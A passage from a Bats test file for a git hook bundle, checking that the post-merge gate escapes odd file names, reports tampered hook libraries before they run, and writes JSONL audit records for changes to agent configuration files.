  [ "$stderr" = "tcs-git-helpers: $_WARN integrity manifest has 4 unreadable line(s), not checked $_EM re-run /tcs-git-helpers:git-setup --update" ]
}

@test "gate: hostile executable file name is shown escaped" {
  _install_bundle
  local evil=$'x\033[31my'
  printf '#!/bin/sh\n' > "$REPO/.githooks/$evil"
  chmod +x "$REPO/.githooks/$evil"
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  _lacks "$stderr" $'\033'
  _has "$stderr" "not installed by setup: .githooks/x??31my"
}

@test "gate: tamper notice prints before a planted lib runs" {
  _install_bundle
  printf 'printf "PLANTED-LIB-SOURCED\\n" >&2\n' >> "$REPO/.githooks/lib-config-parser.sh"
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  local notice marker
  notice="$(_stderr_index_of "differs from setup: .githooks/lib-config-parser.sh")"
  marker="$(_stderr_index_of "PLANTED-LIB-SOURCED")"
  [ "$notice" -ge 0 ]
  [ "$marker" -ge 0 ]
  [ "$notice" -lt "$marker" ]
}

@test "gate: linked worktree notice carries the older-bundle note" {
  _install_bundle
  local wt
  wt="$(mktemp -d "${TMPDIR:-/tmp}/tcs-post-merge-wt.XXXXXX")"
  rmdir "$wt"
  git -C "$REPO" worktree add -q "$wt" -b wt-branch
  cp -R "$REPO/.githooks" "$wt/.githooks"
  printf '# older bundle\n' >> "$wt/.githooks/lib-harness.sh"

  run --separate-stderr bash -c 'cd "$1" && bash .githooks/post-merge 0' _ "$wt"

  git -C "$REPO" worktree remove --force "$wt" 2>/dev/null || rm -rf "$wt"
  [ "$status" -eq 0 ]
  _has "$stderr" "$(_tamper_line lib-harness.sh) (expected in a worktree on a branch with an older hook bundle)"
}

@test "gate: main worktree notice has no worktree note" {
  _install_bundle
  printf '# planted\n' >> "$REPO/.githooks/lib-harness.sh"
  _no_op_pull_state

  _run_installed 0

  [ "$status" -eq 0 ]
  _lacks "$stderr" "expected in a worktree"
  [ "${stderr_lines[0]}" = "$(_tamper_line lib-harness.sh)" ]
}

@test "gate: run without git's argument skips the gate" {
  _install_bundle
  printf '# planted\n' >> "$REPO/.githooks/lib-bundle.sh"

  _run_installed

  [ "$status" -eq 0 ]
  _lacks "$stderr" "differs from setup"
  _lacks "$stderr" "harness check"
  [ -z "$output" ]
}

# ---------------------------------------------------------------------------
# Audit trail of harness warnings (spec 028 F9, #345; SDD ADR-11,
# Internal API Changes: TCS_AUDIT_TMP, _audit_stage). Records land in
# $CLAUDE_PLUGIN_DATA/audit/harness.jsonl (sandboxed by setup).
# ---------------------------------------------------------------------------

# Commit .githooks/.config with TCS_ENABLE_HARNESS_CHECK=0 to the current
# branch, so the before tree of the next pull disables the harness check.
_commit_harness_disabled() {
  printf 'TCS_ENABLE_HARNESS_CHECK=0\n' > "$REPO/.githooks/.config"
  git -C "$REPO" add -f -- .githooks/.config
  git -C "$REPO" commit -q -m "chore: disable harness check"
}

@test "audit: pull with a critical change writes one record with hook, op and range (AC-9.1)" {
  _install_bundle
  _ff_pull_adding ".claude/settings.json"
  export TCS_AUDIT_NOW="2026-12-23T10:15:02Z"

  _run_installed 0

  [ "$status" -eq 0 ]
  [ -z "$output" ]
  _has "$stderr" "critical: '.claude/settings.json'"
  [ "$(_audit_count)" -eq 1 ]
  _audit_valid_json
  local rec
  rec="$(cat "$(_audit_log)")"
  _has "$rec" '"ts":"2026-12-23T10:15:02Z"'
  _has "$rec" "\"hook\":\"post-merge\",\"op\":\"merge\",\"range\":\"$(_short ORIG_HEAD)..$(_short HEAD)\",\"gate\":\"ok\""
  _has "$rec" '"paths":[".claude/settings.json"],"paths_total":1'
}

@test "audit: lib tamper records the tamper entry, also with the harness check disabled (AC-9.2)" {
  _install_bundle
  _commit_harness_disabled
  printf '# planted\n' >> "$REPO/.githooks/lib-harness.sh"
  _ff_pull_adding ".claude/settings.json"

  _run_installed 0

  [ "$status" -eq 0 ]
  [ -z "$output" ]
  _has "$stderr" "$(_tamper_line lib-harness.sh)"
  _has "$stderr" "harness check disabled"
  _lacks "$stderr" "critical:"
  [ "$(_audit_count)" -eq 1 ]
  _audit_valid_json
  local rec
  rec="$(cat "$(_audit_log)")"
  _has "$rec" '"gate":"tamper","tamper":[{"file":"lib-harness.sh","reason":"differs"}],"tamper_total":1'
  _has "$rec" '"paths":[],"paths_total":0'
}

@test "audit: instruction-only pull writes no record (AC-9.4)" {
  _install_bundle
  _ff_pull_adding "CLAUDE.md"

  _run_installed 0

  [ "$status" -eq 0 ]
  _has "$stderr" "agent instruction files changed"
  [ "$(_audit_count)" -eq 0 ]
}

@test "audit: unwritable audit dir and failing mktemp leave stderr and status unchanged (AC-9.7)" {
  _install_bundle
  _ff_pull_adding ".claude/settings.json"
  local base="$CLAUDE_PLUGIN_DATA" want_err

  # Recording works.
  _run_installed 0
  [ "$status" -eq 0 ]
  [ "$(_audit_count)" -eq 1 ]
  want_err="$stderr"
  _has "$want_err" "critical: '.claude/settings.json'"

  # Audit dir not creatable: a file sits where the directory would go.
  export CLAUDE_PLUGIN_DATA="$BATS_TEST_TMPDIR/blocked"
  mkdir -p "$CLAUDE_PLUGIN_DATA/cache"
  printf 'x\n' > "$CLAUDE_PLUGIN_DATA/audit"
  _run_installed 0
  [ "$status" -eq 0 ]
  [ -z "$output" ]
  [ "$stderr" = "$want_err" ]

  # The entry file's mktemp -d fails: no hand-off directory.
  export CLAUDE_PLUGIN_DATA="$base"
  _stub_mktemp_fail_once "$BATS_TEST_TMPDIR/stub"
  export PATH="$BATS_TEST_TMPDIR/stub:$PATH"
  _run_installed 0
  [ "$status" -eq 0 ]
  [ -z "$output" ]
  [ "$stderr" = "$want_err" ]
  [ -e "$BATS_TEST_TMPDIR/stub/.failed" ]
  # Gate ok and no paths handed over: nothing to record.
  [ "$(_audit_count)" -eq 1 ]
}

@test "audit: a TCS_AUDIT_TMP from the environment is ignored and the own one removed" {
  _install_bundle
  _ff_pull_adding ".claude/settings.json"
  local planted="$BATS_TEST_TMPDIR/planted" hooktmp="$BATS_TEST_TMPDIR/hooktmp"
  mkdir -p "$planted" "$hooktmp"
  printf '1\t0\tforged..range\n.forged/path\n' > "$planted/paths"
  export TCS_AUDIT_TMP="$planted"
  export TMPDIR="$hooktmp"

  _run_installed 0

  [ "$status" -eq 0 ]
  [ "$(_audit_count)" -eq 1 ]
  local rec
  rec="$(cat "$(_audit_log)")"
  _lacks "$rec" "forged"
  _has "$rec" '"paths":[".claude/settings.json"]'
  # The planted directory is neither used nor removed; the hook's own is gone.
  [ -f "$planted/paths" ]
  [ -z "$(ls -A "$hooktmp")" ]
}

@test "audit: gate ok without a critical change does not start the audit subshell" {
  _install_bundle
  printf ': > "%s/audit-sourced"\n' "$BATS_TEST_TMPDIR" >> "$REPO/.githooks/lib-audit.sh"
  _write_manifest
  _ff_pull_adding "CLAUDE.md"

  _run_installed 0

  [ "$status" -eq 0 ]
  [ ! -e "$BATS_TEST_TMPDIR/audit-sourced" ]

  # Control: a critical change does source lib-audit.sh.
  _ff_pull_adding_again() {
    git -C "$REPO" checkout -q incoming
    _commit_file ".mcp.json" '{}'
    git -C "$REPO" checkout -q main
    git -C "$REPO" merge -q --ff-only incoming
  }
  _ff_pull_adding_again
  _run_installed 0
  [ "$status" -eq 0 ]
  [ -e "$BATS_TEST_TMPDIR/audit-sourced" ]
}

@test "audit: run by hand without arguments still runs the stale-branch stage" {
  _install_bundle
  _ff_pull_adding ".claude/settings.json"
  GH_STUB_SCENARIO="stale-3-branches"

  _run_installed

  [ "$status" -eq 0 ]
  [ -z "$output" ]
  _has "$stderr" "feat/stale-a"
  _lacks "$stderr" "unbound"
  [ "$(_audit_count)" -eq 0 ]
}
